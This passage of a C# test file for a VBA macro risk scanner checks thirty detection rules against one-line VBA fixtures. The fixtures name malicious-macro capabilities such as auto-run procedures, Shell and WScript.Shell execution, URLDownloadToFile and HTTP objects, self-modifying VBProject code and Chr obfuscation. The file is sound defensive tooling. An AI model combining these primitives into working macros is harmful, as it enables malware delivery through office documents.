// Copyright (c) PowerSharp contributors. Licensed under the MIT license.

using PowerSharp.Testing;
using PowerSharp.Vba;
using PowerSharp.Vba.Risk;
using PowerSharp.Vba.Risk.Rules;

namespace PowerSharp.Tests.Vba.Risk;

/// <summary>
/// Tests of the capability rules VBAR001 to VBAR030 of the default rule table (T33.08.02, FR-VBA-161 to FR-VBA-166, FR-VBA-169,
/// TR-VBA-006). Every rule has positive fixtures (a source, the rule that must report it and the exact text it reports) and negative
/// fixtures (sources that look similar and must not report it). The sources and the expected texts are written out by hand; a fixture
/// states the module kind when the rule applies to some kinds only.
/// </summary>
[TestClass]
public sealed class CapabilityRuleTests
{
    private const string Standard = nameof(VbaModuleKind.Standard);
    private const string Class = nameof(VbaModuleKind.Class);
    private const string Document = nameof(VbaModuleKind.Document);
    private const string Designer = nameof(VbaModuleKind.Designer);

    // A 64-character text of the base64 alphabet that has lower-case and upper-case letters and digits, built by repeating a block of 8.
    private static readonly string s_block = "aB3dE5+/";

    // Positive fixtures: rule, module kind, source, the text the rule reports, the line it reports.
    private static readonly (string Rule, string Kind, string Source, string Text, int Line)[] s_positive =
    [
        // VBAR001 auto-run procedures
        ("VBAR001", Standard, "Sub Auto_Open()", "Sub Auto_Open", 1),
        ("VBAR001", Standard, "Public Sub AUTOEXEC()", "Public Sub AUTOEXEC", 1),
        ("VBAR001", Standard, "Private Function Auto_Close() As Boolean", "Private Function Auto_Close", 1),
        ("VBAR001", Standard, "  Public Static Sub Auto_Exec ()", "Public Static Sub Auto_Exec", 1),
        ("VBAR001", Standard, "Option Explicit\r\nSub AutoExec()", "Sub AutoExec", 2),

        // VBAR002 slide show event procedures
        ("VBAR002", Standard, "Sub OnSlideShowPageChange(ByVal Wn As SlideShowWindow)", "Sub OnSlideShowPageChange", 1),
        ("VBAR002", Standard, "Public Sub onslideshowterminate()", "Public Sub onslideshowterminate", 1),

        // VBAR003 document and application event handlers
        ("VBAR003", Document, "Private Sub Document_Open()", "Private Sub Document_Open", 1),
        ("VBAR003", Class, "Private Sub App_PresentationOpen(ByVal Pres As Presentation)", "Private Sub App_PresentationOpen", 1),
        ("VBAR003", Class, "Sub Slide_Activate()", "Sub Slide_Activate", 1),
        ("VBAR003", Document, "Private Sub Worksheet_Activate()", "Private Sub Worksheet_Activate", 1),

        // VBAR004 Shell function
        ("VBAR004", Standard, "x = Shell(\"calc.exe\", 1)", "Shell", 1),
        ("VBAR004", Standard, "Call VBA.Interaction.Shell(cmd)", "VBA.Interaction.Shell", 1),
        ("VBAR004", Standard, "SHELL cmd$", "SHELL", 1),

        // VBAR005 WScript.Shell
        ("VBAR005", Standard, "Set sh = CreateObject(\"WScript.Shell\")", "CreateObject(\"WScript.Shell\"", 1),
        ("VBAR005", Standard, "Set sh = GetObject (\"wscript.shell\")", "GetObject (\"wscript.shell\"", 1),
        ("VBAR005", Standard, "Set sh = CreateObject(\"WScript.Shell.1\")", "CreateObject(\"WScript.Shell.1\"", 1),

        // VBAR006 Shell.Application
        ("VBAR006", Standard, "Set sa = CreateObject(\"Shell.Application\")", "CreateObject(\"Shell.Application\"", 1),

        // VBAR007 Exec
        ("VBAR007", Standard, "Set p = sh.Exec(\"cmd /c dir\")", ".Exec", 1),
        ("VBAR007", Standard, "Set p = CreateObject(\"WScript.Shell\") _\r\n    .Exec(c)", ".Exec", 2),

        // VBAR008 Run
        ("VBAR008", Standard, "sh.Run \"notepad\", 1", ".Run", 1),
        ("VBAR008", Standard, "ActivePresentation.SlideShowSettings.Run", ".Run", 1),
        ("VBAR008", Standard, "Application.Run \"Module1.Go\"", ".Run", 1),

        // VBAR009 FileSystemObject
        ("VBAR009", Standard, "Set fso = CreateObject(\"Scripting.FileSystemObject\")", "CreateObject(\"Scripting.FileSystemObject\"", 1),

        // VBAR010 Outlook
        ("VBAR010", Standard, "Set ol = CreateObject(\"Outlook.Application\")", "CreateObject(\"Outlook.Application\"", 1),

        // VBAR011 Word, Excel, Access
        ("VBAR011", Standard, "Set w = CreateObject(\"Word.Application\")", "CreateObject(\"Word.Application\"", 1),
        ("VBAR011", Standard, "Set x = GetObject(\"Excel.Application\")", "GetObject(\"Excel.Application\"", 1),
        ("VBAR011", Standard, "Set a = CreateObject(\"Access.Application.16\")", "CreateObject(\"Access.Application.16\"", 1),

        // VBAR012 HTTP client objects
        ("VBAR012", Standard, "Set h = CreateObject(\"MSXML2.XMLHTTP\")", "CreateObject(\"MSXML2.XMLHTTP\"", 1),
        ("VBAR012", Standard, "Set h = CreateObject(\"Msxml2.ServerXMLHTTP.6.0\")", "CreateObject(\"Msxml2.ServerXMLHTTP.6.0\"", 1),
        ("VBAR012", Standard, "Set h = CreateObject(\"Microsoft.XMLHTTP\")", "CreateObject(\"Microsoft.XMLHTTP\"", 1),
        ("VBAR012", Standard, "Set h = CreateObject(\"WinHttp.WinHttpRequest.5.1\")", "CreateObject(\"WinHttp.WinHttpRequest.5.1\"", 1),

        // VBAR013 Internet Explorer
        ("VBAR013", Standard, "Set ie = CreateObject(\"InternetExplorer.Application\")", "CreateObject(\"InternetExplorer.Application\"", 1),
        ("VBAR013", Standard, "Set ie = CreateObject(\"InternetExplorerMedium.Application\")", "CreateObject(\"InternetExplorerMedium.Application\"", 1),

        // VBAR014 URLDownloadToFile
        ("VBAR014", Standard, "r = URLDownloadToFile(0, u, f, 0, 0)", "URLDownloadToFile", 1),
        ("VBAR014", Standard, "URLDownloadToFileA 0, u, f, 0, 0", "URLDownloadToFileA", 1),
        ("VBAR014", Standard, "Call urldownloadtofilew(0, u, f, 0, 0)", "urldownloadtofilew", 1),

        // VBAR015 ADODB.Stream
        ("VBAR015", Standard, "Set st = CreateObject(\"ADODB.Stream\")", "CreateObject(\"ADODB.Stream\"", 1),

        // VBAR016 sockets
        ("VBAR016", Standard, "Set w = CreateObject(\"MSWinsock.Winsock\")", "CreateObject(\"MSWinsock.Winsock\"", 1),
        ("VBAR016", Standard, "r = WSAStartup(514, data)", "WSAStartup", 1),

        // VBAR017 declarations of network libraries
        (
            "VBAR017",
            Standard,
            "Private Declare PtrSafe Function URLDownloadToFileA Lib \"urlmon\" (ByVal a As Long) As Long",
            "Private Declare PtrSafe Function URLDownloadToFileA Lib \"urlmon\"",
            1),
        (
            "VBAR017",
            Standard,
            "Declare Function InternetOpenA Lib \"C:\\Windows\\System32\\WININET.DLL\" () As Long",
            "Declare Function InternetOpenA Lib \"C:\\Windows\\System32\\WININET.DLL\"",
            1),
        ("VBAR017", Class, "Declare Function socket Lib \"ws2_32.dll\" () As Long", "Declare Function socket Lib \"ws2_32.dll\"", 1),
        ("VBAR017", Standard, "Declare Function WinHttpOpen Lib \"winhttp\" () As Long", "Declare Function WinHttpOpen Lib \"winhttp\"", 1),

        // VBAR018 Application.Run with a computed name
        ("VBAR018", Standard, "Application.Run name", "Application.Run", 1),
        ("VBAR018", Standard, "Application.Run \"Mod.\" & procName", "Application.Run", 1),
        ("VBAR018", Standard, "Application.Run(prefix & \".Go\")", "Application.Run", 1),
        ("VBAR018", Standard, "application.run (names(i)), 1", "application.run", 1),

        // VBAR019 Eval and ExecuteExcel4Macro
        ("VBAR019", Standard, "v = Eval(expr)", "Eval", 1),
        ("VBAR019", Standard, "v = Application.ExecuteExcel4Macro(\"GET.WORKSPACE(1)\")", "ExecuteExcel4Macro", 1),

        // VBAR020 Environ
        ("VBAR020", Standard, "p = Environ(\"TEMP\")", "Environ", 1),
        ("VBAR020", Standard, "p = Environ$(\"APPDATA\") & \"\\x\"", "Environ", 1),

        // VBAR021 Chr-heavy string building
        (
            "VBAR021",
            Standard,
            "s = Chr(72) & Chr(101) & Chr(108) & Chr(108) & Chr(111) & Chr(32) & Chr(87) & Chr(111)",
            "Chr(72) & Chr(101) & Chr(108) & Chr(108) & Chr(111) & Chr(32) & Chr(87) & Chr",
            1),
        (
            "VBAR021",
            Standard,
            "s = Chr(1) & ChrW(2) & Chr$(3) & Chr(4) & ChrW(5) & Chr(6) & Chr(7) & ChrB(8)",
            "Chr(1) & ChrW(2) & Chr$(3) & Chr(4) & ChrW(5) & Chr(6) & Chr(7) & ChrB",
            1),
        (
            "VBAR021",
            Standard,
            "s = Chr(1) & Chr(2) & Chr(3) & Chr(4) & _\r\nChr(5) & Chr(6) & Chr(7) & Chr(8)",
            "Chr(1) & Chr(2) & Chr(3) & Chr(4) &  Chr(5) & Chr(6) & Chr(7) & Chr",
            1),

        // VBAR022 base64-looking literal
        ("VBAR022", Standard, "p = \"" + Repeat(s_block, 64) + "\"", "\"" + Repeat(s_block, 64) + "\"", 1),
        ("VBAR022", Standard, "p = \"" + Repeat(s_block, 70) + "\" & x", "\"" + Repeat(s_block, 70) + "\"", 1),
        ("VBAR022", Standard, "p = \"" + Repeat(s_block, 62) + "==\"", "\"" + Repeat(s_block, 62) + "==\"", 1),

        // VBAR023 VBA project access
        ("VBAR023", Standard, "Set p = ActivePresentation.VBProject", "VBProject", 1),
        ("VBAR023", Standard, "For Each c In p.VBComponents", "VBComponents", 1),
        ("VBAR023", Standard, "Set p = Application.VBE.ActiveVBProject", ".VBE", 1),
        ("VBAR023", Standard, "Set p = VBE.ActiveVBProject", "ActiveVBProject", 1),

        // VBAR024 code written into the project
        ("VBAR024", Standard, "c.CodeModule.AddFromString code", ".AddFromString", 1),
        ("VBAR024", Standard, "c.CodeModule.InsertLines 1, s", ".InsertLines", 1),
        ("VBAR024", Standard, "c.CodeModule.AddFromFile f", ".AddFromFile", 1),
        ("VBAR024", Standard, "c.CodeModule.ReplaceLine 1, s", ".ReplaceLine", 1),

        // VBAR025 Open for Output or Append
        ("VBAR025", Standard, "Open \"c:\\x.txt\" For Output As #1", "Open \"c:\\x.txt\" For Output", 1),
        ("VBAR025", Standard, "open f for append as #2", "open f for append", 1),

        // VBAR026 CreateTextFile
        ("VBAR026", Standard, "Set t = fso.CreateTextFile(\"a.txt\")", ".CreateTextFile", 1),

        // VBAR027 SaveToFile
        ("VBAR027", Standard, "st.SaveToFile \"a.bin\", 2", ".SaveToFile", 1),

        // VBAR028 Kill
        ("VBAR028", Standard, "Kill \"c:\\tmp\\x.txt\"", "Kill", 1),
        ("VBAR028", Standard, "If Dir(f) <> \"\" Then Kill f", "Kill", 1),

        // VBAR029 registry
        ("VBAR029", Standard, "sh.RegWrite \"HKCU\\Software\\x\", 1, \"REG_DWORD\"", ".RegWrite", 1),
        ("VBAR029", Standard, "v = sh.RegRead(\"HKCU\\Software\\x\")", ".RegRead", 1),
        ("VBAR029", Standard, "sh.RegDelete \"HKCU\\Software\\x\"", ".RegDelete", 1),

        // VBAR030 Declare
        (
            "VBAR030",
            Standard,
            "Private Declare PtrSafe Function GetTickCount Lib \"kernel32\" () As Long",
            "Private Declare PtrSafe Function GetTickCount Lib \"kernel32\"",
            1),
        ("VBAR030", Class, "Declare Sub Sleep Lib \"kernel32\" (ByVal ms As Long)", "Declare Sub Sleep Lib \"kernel32\"", 1),
        ("VBAR030", Standard, "Public Declare Function GetUser Lib \"advapi32.dll\" Alias \"GetUserNameA\" () As Long", "Public Declare Function GetUser Lib \"advapi32.dll\" Alias \"GetUserNameA\"", 1),
    ];

    // Negative fixtures: rule, module kind and a source that looks similar and must not be reported by the rule.
    private static readonly (string Rule, string Kind, string Source)[] s_negative =
    [
        ("VBAR001", Class, "Sub Auto_Open()"),
        ("VBAR001", Document, "Sub Auto_Close()"),
        ("VBAR001", Standard, "Sub Auto_Opener()"),
        ("VBAR001", Standard, "Sub AutoOpen()"),
        ("VBAR001", Standard, "x = Auto_Open()"),
        ("VBAR001", Standard, "' Sub Auto_Open()"),
        ("VBAR001", Standard, "Rem Sub Auto_Exec()"),
        ("VBAR001", Standard, "s = \"Sub Auto_Open()\""),
        ("VBAR001", Standard, "Call Auto_Open"),

        ("VBAR002", Standard, "Sub OnSlideShowPageChanged()"),
        ("VBAR002", Document, "Sub OnSlideShowTerminate()"),
        ("VBAR002", Standard, "OnSlideShowPageChange Wn"),

        ("VBAR003", Standard, "Sub Document_Open()"),
        ("VBAR003", Document, "Sub Document_Opened()"),
        ("VBAR003", Document, "Sub _Activate()"),
        ("VBAR003", Designer, "Sub UserForm_Activate()"),
        ("VBAR003", Class, "Function Appointments() As Long"),
        ("VBAR003", Class, "Sub Slide_Activated()"),
        ("VBAR003", Class, "x = App_Count"),

        ("VBAR004", Standard, "x = ShellExecute(0)"),
        ("VBAR004", Standard, "y = \"Shell\""),
        ("VBAR004", Standard, "' Shell \"calc\""),
        ("VBAR004", Standard, "ShellFolder = 1"),
        ("VBAR004", Standard, "Dim MyShell As Long"),
        ("VBAR004", Standard, "Set o = CreateObject(\"Shell.Application\")"),

        ("VBAR005", Standard, "Set sh = CreateObject(\"WScript.Network\")"),
        ("VBAR005", Standard, "s = \"WScript.Shell\""),
        ("VBAR005", Standard, "Set sh = CreateObject(progId)"),
        ("VBAR005", Standard, "' Set sh = CreateObject(\"WScript.Shell\")"),
        ("VBAR005", Standard, "Set sh = Foo(\"WScript.Shell\")"),
        ("VBAR005", Standard, "Set sh = MyCreateObject(\"WScript.Shell\")"),

        ("VBAR006", Standard, "Set sa = CreateObject(\"Shell.Explorer\")"),
        ("VBAR006", Standard, "s = \"Shell.Application\""),

        ("VBAR007", Standard, "x = Executive"),
        ("VBAR007", Standard, "o.ExecuteMso \"Copy\""),
        ("VBAR007", Standard, "Exec = 1"),
        ("VBAR007", Standard, "s = \"o.Exec\""),

        ("VBAR008", Standard, "x = .Running"),
        ("VBAR008", Standard, "Run = 3"),
        ("VBAR008", Standard, "DoRun x"),
        ("VBAR008", Standard, "s = \".Run\""),
        ("VBAR008", Standard, "sh.RunAs = 1 ' .Run later"),

        ("VBAR009", Standard, "Set d = CreateObject(\"Scripting.Dictionary\")"),
        ("VBAR009", Standard, "s = \"Scripting.FileSystemObject\""),

        ("VBAR010", Standard, "Set e = CreateObject(\"Outlook.Explorer\")"),
        ("VBAR010", Standard, "s = \"Outlook.Application\""),

        ("VBAR011", Standard, "Set s = CreateObject(\"Excel.Sheet\")"),
        ("VBAR011", Standard, "Set p = CreateObject(\"PowerPoint.Application\")"),
        ("VBAR011", Standard, "Set w = CreateObject(\"MyWord.Application\")"),

        ("VBAR012", Standard, "Set d = CreateObject(\"MSXML2.DOMDocument\")"),
        ("VBAR012", Standard, "Set d = CreateObject(\"Microsoft.XMLDOM\")"),
        ("VBAR012", Standard, "s = \"MSXML2.XMLHTTP\""),

        ("VBAR013", Standard, "Set e = CreateObject(\"Shell.Explorer\")"),
        ("VBAR013", Standard, "Set e = CreateObject(\"InternetExplorer.Foo\")"),

        ("VBAR014", Standard, "URLDownloadToFileX 0"),
        ("VBAR014", Standard, "u = \"URLDownloadToFile\""),
        ("VBAR014", Standard, "' URLDownloadToFile 0, u, f, 0, 0"),
        ("VBAR014", Standard, "MyURLDownloadToFile 0"),

        ("VBAR015", Standard, "Set c = CreateObject(\"ADODB.Connection\")"),
        ("VBAR015", Standard, "s = \"ADODB.Stream\""),

        ("VBAR016", Standard, "Set w = CreateObject(\"MSComm.Winsock\")"),
        ("VBAR016", Standard, "r = WSAStartupX(514)"),
        ("VBAR016", Standard, "' WSAStartup"),

        ("VBAR017", Standard, "Declare Function GetTickCount Lib \"kernel32\" () As Long"),
        ("VBAR017", Standard, "Declare Function Foo Lib \"urlmonitor\" () As Long"),
        ("VBAR017", Standard, "' Declare Function X Lib \"urlmon\" () As Long"),
        ("VBAR017", Standard, "s = \"Declare Function X Lib \"\"urlmon\"\" ()\""),
        ("VBAR017", Standard, "Declare Function Foo () As Long"),

        ("VBAR018", Standard, "Application.Run \"Mod.Proc\""),
        ("VBAR018", Standard, "Application.Run(\"Mod.Proc\", 1)"),
        ("VBAR018", Standard, "Application.Run"),
        ("VBAR018", Standard, "MyApplication.Run name"),
        ("VBAR018", Standard, "Application.Running name"),
        ("VBAR018", Standard, "s = \"Application.Run name\""),

        ("VBAR019", Standard, "x = Evaluate(a)"),
        ("VBAR019", Standard, "s = \"Eval\""),
        ("VBAR019", Standard, "Dim Evaluation As Long"),
        ("VBAR019", Standard, "Application.ExecuteExcel4MacroX 1"),

        ("VBAR020", Standard, "Environment = 1"),
        ("VBAR020", Standard, "s = \"Environ\""),
        ("VBAR020", Standard, "' p = Environ(\"TEMP\")"),

        ("VBAR021", Standard, "s = Chr(1) & Chr(2) & Chr(3) & Chr(4) & Chr(5) & Chr(6) & Chr(7)"),
        ("VBAR021", Standard, "s = Chr(34) & name & Chr(34)"),
        ("VBAR021", Standard, "s = Chr(13) & Chr(10)"),
        ("VBAR021", Standard, "s = \"Chr(1) Chr(2) Chr(3) Chr(4) Chr(5) Chr(6) Chr(7) Chr(8) Chr(9)\""),
        ("VBAR021", Standard, "s = Chr(1) & Chr(2) & Chr(3) & Chr(4) & Chr(5) ' Chr(6) Chr(7) Chr(8) Chr(9)"),
        ("VBAR021", Standard, "s = Chr(1) & Chr(2) & Chr(3) & Chr(4) & Chr(5)\r\nt = Chr(6) & Chr(7) & Chr(8) & Chr(9)"),
        ("VBAR021", Standard, "s = Chr & Chr & Chr & Chr & Chr & Chr & Chr & Chr & Chr"),
        ("VBAR021", Standard, "s = Chrome(1) & Chrome(2) & Chrome(3) & Chrome(4) & Chrome(5) & Chrome(6) & Chrome(7) & Chrome(8)"),

        ("VBAR022", Standard, "p = \"" + Repeat(s_block, 63) + "\""),
        ("VBAR022", Standard, "p = \"" + Repeat("abcdefghijklmnopqrstuvwxyz", 80) + "\""),
        ("VBAR022", Standard, "p = \"" + Repeat("ABCDEFGH", 80) + "\""),
        ("VBAR022", Standard, "p = \"" + Repeat("abcdef0123456789", 8) + "\""),
        ("VBAR022", Standard, "p = \"" + Repeat("aB3dE5 /", 80) + "\""),
        ("VBAR022", Standard, "p = \"" + Repeat("aB3dE5.\\", 80) + "\""),
        ("VBAR022", Standard, "p = \"" + Repeat(s_block, 80)),
        ("VBAR022", Standard, "p = \"" + Repeat("aB3dE5+/", 40) + "\" & \"" + Repeat("aB3dE5+/", 40) + "\""),
        ("VBAR022", Standard, "' p = \"" + Repeat(s_block, 80) + "\""),

        ("VBAR023", Standard, "Dim MyVBProject As Long"),
        ("VBAR023", Standard, "s = \"VBProject\""),
        ("VBAR023", Standard, "n = VBProjects"),
        ("VBAR023", Standard, "x = y.VBEx"),
        ("VBAR023", Standard, "' Set p = ActivePresentation.VBProject"),
        ("VBAR023", Standard, "Dim VBE_Version As Long"),

        ("VBAR024", Standard, "x.InsertLinesX 1"),
        ("VBAR024", Standard, "Call AddFromString(code)"),
        ("VBAR024", Standard, "s = \".InsertLines\""),
        ("VBAR024", Standard, "' c.CodeModule.AddFromFile f"),

        ("VBAR025", Standard, "Open f For Input As #1"),
        ("VBAR025", Standard, "Open f For Binary As #1"),
        ("VBAR025", Standard, "Workbooks.Open \"x\""),
        ("VBAR025", Standard, "s = \"Open f For Output\""),
        ("VBAR025", Standard, "For i = 1 To Output"),
        ("VBAR025", Standard, "' Open f For Output As #1"),

        ("VBAR026", Standard, "Sub CreateTextFile()"),
        ("VBAR026", Standard, "x = fso.CreateTextFileX(a)"),
        ("VBAR026", Standard, "s = \".CreateTextFile\""),

        ("VBAR027", Standard, "st.SaveToFiles 1"),
        ("VBAR027", Standard, "ActivePresentation.SaveAs \"x.pptm\""),
        ("VBAR027", Standard, "SaveToFile = 1"),

        ("VBAR028", Standard, "Killer = 1"),
        ("VBAR028", Standard, "s = \"Kill\""),
        ("VBAR028", Standard, "' Kill x"),
        ("VBAR028", Standard, "Dim Skill As Long"),
        ("VBAR028", Standard, "KillTimer 0, id"),

        ("VBAR029", Standard, "RegWrite \"x\", 1"),
        ("VBAR029", Standard, "x.RegWriteX 1"),
        ("VBAR029", Standard, "SaveSetting \"App\", \"Sec\", \"Key\", \"v\""),
        ("VBAR029", Standard, "s = \"sh.RegRead\""),

        ("VBAR030", Standard, "' Declare Function F Lib \"x\" () As Long"),
        ("VBAR030", Standard, "s = \"Declare Function F Lib x\""),
        ("VBAR030", Standard, "Dim Declared As Long"),
        ("VBAR030", Standard, "Sub DeclareThings()"),
        ("VBAR030", Standard, "Declare = 1"),
        ("VBAR030", Standard, "x = Declare"),
    ];

    // The table as the docs list it: id, category, severity, module kinds ("" for all).
    private static readonly (string Id, MacroCategory Category, MacroSeverity Severity, string Kinds)[] s_table =
    [
        ("VBAR001", MacroCategory.AutoExec, MacroSeverity.Medium, "Standard"),
        ("VBAR002", MacroCategory.AutoExec, MacroSeverity.Low, "Standard"),
        ("VBAR003", MacroCategory.AutoExec, MacroSeverity.Low, "Class,Document"),
        ("VBAR004", MacroCategory.ShellAndProcess, MacroSeverity.High, string.Empty),
        ("VBAR005", MacroCategory.ShellAndProcess, MacroSeverity.High, string.Empty),
        ("VBAR006", MacroCategory.ShellAndProcess, MacroSeverity.High, string.Empty),
        ("VBAR007", MacroCategory.ShellAndProcess, MacroSeverity.Medium, string.Empty),
        ("VBAR008", MacroCategory.ShellAndProcess, MacroSeverity.Low, string.Empty),
        ("VBAR009", MacroCategory.ShellAndProcess, MacroSeverity.Low, string.Empty),
        ("VBAR010", MacroCategory.ShellAndProcess, MacroSeverity.Medium, string.Empty),
        ("VBAR011", MacroCategory.ShellAndProcess, MacroSeverity.Low, string.Empty),
        ("VBAR012", MacroCategory.NetworkAndDownload, MacroSeverity.High, string.Empty),
        ("VBAR013", MacroCategory.NetworkAndDownload, MacroSeverity.Medium, string.Empty),
        ("VBAR014", MacroCategory.NetworkAndDownload, MacroSeverity.High, string.Empty),
        ("VBAR015", MacroCategory.NetworkAndDownload, MacroSeverity.Medium, string.Empty),
        ("VBAR016", MacroCategory.NetworkAndDownload, MacroSeverity.Medium, string.Empty),
        ("VBAR017", MacroCategory.NetworkAndDownload, MacroSeverity.High, string.Empty),
        ("VBAR018", MacroCategory.DynamicCodeAndEvasion, MacroSeverity.Medium, string.Empty),
        ("VBAR019", MacroCategory.DynamicCodeAndEvasion, MacroSeverity.Medium, string.Empty),
        ("VBAR020", MacroCategory.DynamicCodeAndEvasion, MacroSeverity.Low, string.Empty),
        ("VBAR021", MacroCategory.DynamicCodeAndEvasion, MacroSeverity.Medium, string.Empty),
        ("VBAR022", MacroCategory.DynamicCodeAndEvasion, MacroSeverity.Medium, string.Empty),
        ("VBAR023", MacroCategory.DynamicCodeAndEvasion, MacroSeverity.Medium, string.Empty),
        ("VBAR024", MacroCategory.DynamicCodeAndEvasion, MacroSeverity.High, string.Empty),
        ("VBAR025", MacroCategory.FileSystemAndRegistry, MacroSeverity.Low, string.Empty),
        ("VBAR026", MacroCategory.FileSystemAndRegistry, MacroSeverity.Low, string.Empty),
        ("VBAR027", MacroCategory.FileSystemAndRegistry, MacroSeverity.Medium, string.Empty),
        ("VBAR028", MacroCategory.FileSystemAndRegistry, MacroSeverity.Low, string.Empty),
        ("VBAR029", MacroCategory.FileSystemAndRegistry, MacroSeverity.Medium, string.Empty),
        ("VBAR030", MacroCategory.Declare, MacroSeverity.Medium, string.Empty),
    ];

    public static IEnumerable<object[]> PositiveFixtures()
    {
        foreach ((string rule, string kind, string source, string text, int line) in s_positive)
        {
            yield return new object[] { rule, kind, source, text, line };
        }
    }

    public static IEnumerable<object[]> NegativeFixtures()
    {
        foreach ((string rule, string kind, string source) in s_negative)
        {
            yield return new object[] { rule, kind, source };
        }
    }

    private static string Repeat(string block, int length)
    {
        return string.Concat(Enumerable.Repeat(block, (length / block.Length) + 1))[..length];
    }

    private static MacroScanResult ScanDefault(string source, VbaModuleKind kind = VbaModuleKind.Standard)
    {
        return MacroScanner.ScanSource("M", kind, source, MacroRuleTable.Default);
    }

    private static string Describe(MacroScanResult result)
    {
        return string.Join('|', result.Findings.Select(f => f.RuleId + "@" + f.Line + ":" + f.MatchedText));
    }

    // ---- the table

    [TestMethod]
    [Requirement("FR-VBA-169")]
    public void DefaultTable_HoldsTheThirtyRulesWithTheirCategorySeverityAndModuleKinds()
    {
        MacroRuleTable table = MacroRuleTable.Default;

        Assert.AreEqual(1, table.Version);
        Assert.HasCount(s_table.Length, table.Rules);
        for (int i = 0; i < s_table.Length; i++)
        {
            MacroRule rule = table.Rules[i];
            Assert.AreEqual(s_table[i].Id, rule.Id);
            Assert.AreEqual(s_table[i].Category, rule.Category, rule.Id);
            Assert.AreEqual(s_table[i].Severity, rule.Severity, rule.Id);
            Assert.AreEqual(s_table[i].Kinds, string.Join(',', rule.ModuleKinds.Select(k => k.ToString()).Order(StringComparer.Ordinal)), rule.Id);
            Assert.IsFalse(string.IsNullOrWhiteSpace(rule.Title), rule.Id);
            Assert.IsFalse(string.IsNullOrWhiteSpace(rule.Explanation), rule.Id);
            Assert.AreSame(rule, table.Find(rule.Id));
        }

        Assert.AreEqual(30, s_table.Length);
        Assert.AreEqual("VBAR030", s_table[^1].Id);
    }

    [TestMethod]
    [Requirement("FR-VBA-169")]
    public void DefaultTable_RulesHaveDistinctTitlesAndEveryCategoryHasRules()
    {
        MacroRuleTable table = MacroRuleTable.Default;

        Assert.HasCount(30, table.Rules.Select(r => r.Title).Distinct(StringComparer.Ordinal).ToArray());
        foreach (MacroCategory category in Enum.GetValues<MacroCategory>())
        {
            Assert.IsTrue(table.Rules.Any(r => r.Category == category), category.ToString());
        }
    }

    [TestMethod]
    [Requirement("TR-VBA-006")]
    public void EveryRuleHasPositiveAndNegativeFixtures()
    {
        foreach (MacroRule rule in MacroRuleTable.Default.Rules)
        {
            Assert.IsTrue(s_positive.Any(f => f.Rule == rule.Id), "No positive fixture for " + rule.Id);
            Assert.IsGreaterThanOrEqualTo(2, s_negative.Count(f => f.Rule == rule.Id), "Fewer than two negative fixtures for " + rule.Id);
        }

        foreach ((string rule, _, _, _, _) in s_positive)
        {
            Assert.IsNotNull(MacroRuleTable.Default.Find(rule), rule);
        }
    }

    [TestMethod]
    [Requirement("FR-VBA-161")]
    public void AutoRunRules_UseTheNamesOfTheMacroEnumerator()
    {
        string[] expected = ["Auto_Open", "Auto_Close", "Auto_Exec", "AutoExec", "OnSlideShowPageChange", "OnSlideShowTerminate"];
        string[] ruleNames = [.. AutoExecRules.AutoRunNames, .. AutoExecRules.SlideShowNames];

        CollectionAssert.AreEquivalent(expected, ruleNames);
        foreach (string name in ruleNames)
        {
            Assert.IsTrue(MacroEnumerator.IsAutoRunName(name), name);
            Assert.IsTrue(MacroEnumerator.IsAutoRunName(name.ToUpperInvariant()), name);
        }

        Assert.IsFalse(MacroEnumerator.IsAutoRunName("Document_Open"));
    }

    // ---- positive and negative fixtures per rule

    [TestMethod]
    [DynamicData(nameof(PositiveFixtures))]
    [Requirement("TR-VBA-006")]
    public void Rule_ReportsPositiveFixtureOnceAtTheLineWithTheMatchedText(string rule, string kind, string source, string text, int line)
    {
        MacroScanResult result = ScanDefault(source, Enum.Parse<VbaModuleKind>(kind));

        MacroFinding finding = Assert.ContainsSingle(result.Findings.Where(f => f.RuleId == rule), Describe(result));
        Assert.AreEqual(line, finding.Line, source);
        Assert.AreEqual(text, finding.MatchedText, source);
        Assert.AreEqual("M", finding.ModuleName);
        MacroRule definition = MacroRuleTable.Default.Find(rule)!;
        Assert.AreEqual(definition.Category, finding.Category);
        Assert.AreEqual(definition.Severity, finding.Severity);
        Assert.AreEqual(definition.Explanation, finding.Explanation);
    }

    [TestMethod]
    [DynamicData(nameof(NegativeFixtures))]
    [Requirement("TR-VBA-006")]
    public void Rule_DoesNotReportNegativeFixture(string rule, string kind, string source)
    {
        MacroScanResult result = ScanDefault(source, Enum.Parse<VbaModuleKind>(kind));

        Assert.IsFalse(result.Findings.Any(f => f.RuleId == rule), rule + " reported " + Describe(result));
    }

    // ---- rule behaviours that need more than one line

    [TestMethod]
    [Requirement("FR-VBA-166")]
    public void DeclareRule_ReportsLibraryAndFunctionInDetail()
    {
        MacroScanResult result = ScanDefault(
            string.Join(
                "\r\n",
                "Private Declare PtrSafe Function URLDownloadToFileA Lib \"C:\\Windows\\System32\\URLMON.DLL\" Alias \"URLDownloadToFileA\" (ByVal a As Long) As Long",
                "Public Declare Sub Sleep Lib \"kernel32\" (ByVal ms As Long)",
                "Declare Function NoLibrary"));

        MacroFinding[] declares = [.. result.Findings.Where(f => f.RuleId == "VBAR030")];
        Assert.HasCount(3, declares);
        Assert.AreEqual("URLMON!URLDownloadToFileA", declares[0].Detail);
        Assert.AreEqual(1, declares[0].Line);
        Assert.AreEqual("kernel32!Sleep", declares[1].Detail);
        Assert.AreEqual(2, declares[1].Line);
        Assert.AreEqual("?!NoLibrary", declares[2].Detail);
        Assert.AreEqual(3, declares[2].Line);
    }

    [TestMethod]
    [Requirement("FR-VBA-163")]
    public void NetworkDeclareRule_ReportsTheFunctionAndNamesOnlyNetworkLibraries()
    {
        MacroScanResult result = ScanDefault(
            string.Join(
                "\r\n",
                "Declare Function InternetOpenA Lib \"wininet.dll\" (ByVal a As String) As Long",
                "Declare Function GetTickCount Lib \"kernel32\" () As Long",
                "Declare Function connect Lib \"WS2_32\" () As Long"));

        MacroFinding[] network = [.. result.Findings.Where(f => f.RuleId == "VBAR017")];
        Assert.HasCount(2, network);
        Assert.AreEqual("wininet!InternetOpenA", network[0].Detail);
        Assert.AreEqual(1, network[0].Line);
        Assert.AreEqual("WS2_32!connect", network[1].Detail);
        Assert.AreEqual(3, network[1].Line);
    }

    [TestMethod]
    [Requirement("FR-VBA-167")]
    public void Rules_IgnoreCommentsAndStringsButSeeCodeBeforeATrailingComment()
    {
        string source = string.Join(
            "\r\n",
            "' x = Shell(\"calc\")",
            "Rem Set o = CreateObject(\"WScript.Shell\")",
            "s = \"Shell\"",
            "x = Shell(\"calc\") ' started",
            "y = 1 ' Kill f");

        MacroScanResult result = ScanDefault(source);

        Assert.AreEqual("VBAR004@4:Shell", Describe(result));
